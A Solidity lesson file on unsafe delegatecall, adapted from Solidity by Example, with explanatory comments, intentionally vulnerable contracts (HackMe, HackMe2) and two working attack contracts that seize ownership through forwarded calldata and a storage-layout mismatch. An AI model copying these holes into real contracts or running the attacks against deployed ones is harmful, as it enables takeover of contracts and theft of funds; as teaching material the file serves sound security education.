// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 05 - Unsafe Delegatecall
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/delegatecall/), MIT.
 *
 * WARNING: HackMe and HackMe2 are INTENTIONALLY VULNERABLE. Do not deploy them.
 *
 * BACKGROUND
 *   A.delegatecall(B) runs B's CODE using A's STORAGE, msg.sender and msg.value.
 *   B's code writes by SLOT NUMBER, not by variable name. Two rules follow:
 *     1. delegatecall keeps the caller's context (msg.sender, storage, balance).
 *     2. Both contracts must have the SAME storage layout.
 *
 * CASE 1 - forwarding arbitrary calldata
 *   HackMe forwards any unknown call to Lib with delegatecall. Lib.pwn() sets
 *   slot 0 (`owner`) to msg.sender - and inside HackMe slot 0 is ALSO `owner`.
 *   Anyone becomes owner by calling HackMe with the pwn() selector.
 *
 * CASE 2 - storage layout mismatch
 *   Lib2 writes `someNumber` to slot 0, but in HackMe2 slot 0 is `lib`.
 *   Step 1: call doSomething(uint256(uint160(attacker))) -> HackMe2.lib = attacker.
 *   Step 2: call doSomething(1) -> now delegatecalls the ATTACKER's code, which
 *           writes slot 1 (`owner`) = attacker.
 *
 * THE FIX
 *   - Never delegatecall into code you do not control, or with user calldata.
 *   - Make libraries stateless (`library` keyword), or share one storage layout
 *     (or use EIP-1967 / ERC-7201 namespaced slots, see advanced-solidity).
 */

// ---------------------------------------------------------------- Case 1
contract Lib {
    address public owner;

    function pwn() public {
        owner = msg.sender;
    }
}

contract HackMe {
    address public owner; // slot 0 (same slot Lib writes to)
    Lib public lib;

    constructor(Lib _lib) {
        owner = msg.sender;
        lib = _lib;
    }

    fallback() external payable {
        (bool ok,) = address(lib).delegatecall(msg.data);
        require(ok, "delegatecall failed");
    }
}

contract DelegatecallAttack1 {
    address public immutable hackMe;

    constructor(address _hackMe) {
        hackMe = _hackMe;
    }

    function attack() public {
        (bool ok,) = hackMe.call(abi.encodeWithSignature("pwn()"));
        require(ok, "attack failed");
    }
}

// ---------------------------------------------------------------- Case 2
contract Lib2 {
    uint256 public someNumber; // slot 0

    function doSomething(uint256 _num) public {
        someNumber = _num;
    }
}

contract HackMe2 {
    address public lib; // slot 0  <-- Lib2 overwrites THIS
    address public owner; // slot 1
    uint256 public someNumber; // slot 2

    constructor(address _lib) {
        lib = _lib;
        owner = msg.sender;
    }

    function doSomething(uint256 _num) public {
        (bool ok,) = lib.delegatecall(abi.encodeWithSignature("doSomething(uint256)", _num));
        require(ok, "delegatecall failed");
    }
}

contract DelegatecallAttack2 {
    // Same layout as HackMe2 so our code writes the right slots
    address public lib;
    address public owner;
    uint256 public someNumber;

    HackMe2 public immutable hackMe;

    constructor(HackMe2 _hackMe) {
        hackMe = _hackMe;
    }

    function attack() public {
        hackMe.doSomething(uint256(uint160(address(this)))); // lib = this
        hackMe.doSomething(1); // now runs OUR doSomething below
    }

    // Executed via delegatecall inside HackMe2's storage
    function doSomething(uint256) public {
        owner = msg.sender; // msg.sender is this attack contract
    }
}
